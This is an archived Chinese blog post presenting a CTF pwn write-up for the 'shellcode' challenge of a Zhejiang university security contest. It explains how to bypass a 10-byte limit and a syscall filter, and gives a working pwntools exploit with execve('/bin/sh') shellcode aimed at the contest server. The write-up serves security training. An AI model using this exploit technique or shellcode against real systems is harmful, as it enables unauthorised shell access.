---
title: 第七届浙江省大学生网络与信息安全竞赛 初赛 - shellcode
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2025/02/20/shellcode
published_at: '2025-02-20'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:473cc62c60e7d18ba6c8de36f3bfaf64114559f58b158f94d5be260e560de3c6
---

> **原文标题**：第七届浙江省大学生网络与信息安全竞赛 初赛 - shellcode
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2025/02/20/shellcode>
> **发布日期**：2025-02-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | amd64 |
| RELRO | Full |
| Canary | on |
| NX | on |
| PIE | on |
| strip | no |

## 解题思路

程序允许输入10字节的shellcode，并且过滤了`syscall(0f 05)`。由于有限制，shellcode不能直接写`read`，
字节数会超。由于`call`会在栈上留下一个返回地址，相当于间接拿到了pieBase。

![stack](./images/01.webp)

回看`main`函数，其中在`read(0, buf, 10)`时，程序依次设置了rdx, rsi和rdi，
因此我们可以设置好rdx，然后跳回去让程序自己设置rsi和rdi，实现大量字符串写入。
由于`memmem`比较时只比较前10个字符，而`execve`的shellcode的`syscall`在10字节之外，
因此都不需要patch就能拿shell。

shellcode开头还有一个push pop，是因为本地测试时好像偶尔会吞2个字节。

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
context.arch = 'amd64'
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './shellcode'

def payload(lo: int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh, 'b *$rebase(0x1424)')
    else:
        sh = remote('139.155.126.78', 39581)

    # set rdx and return to 0x13e2
    sh.sendafter(b'input', asm('sub qword ptr [rsp], 68; push rcx; pop rdx; ret;'))
    sleep(0.5)
    code = '''
    push rdx
    pop rdx
    mov rbx, 0x68732f6e69622f
    push rbx
    push rsp
    pop rdi
    xor esi, esi
    xor edx, edx
    push 0x3b
    pop rax
    syscall
    '''
    shc = asm(code)
    sh.send(shc)

    sh.clean()
    sh.interactive()
```

![flag](./images/02.webp)
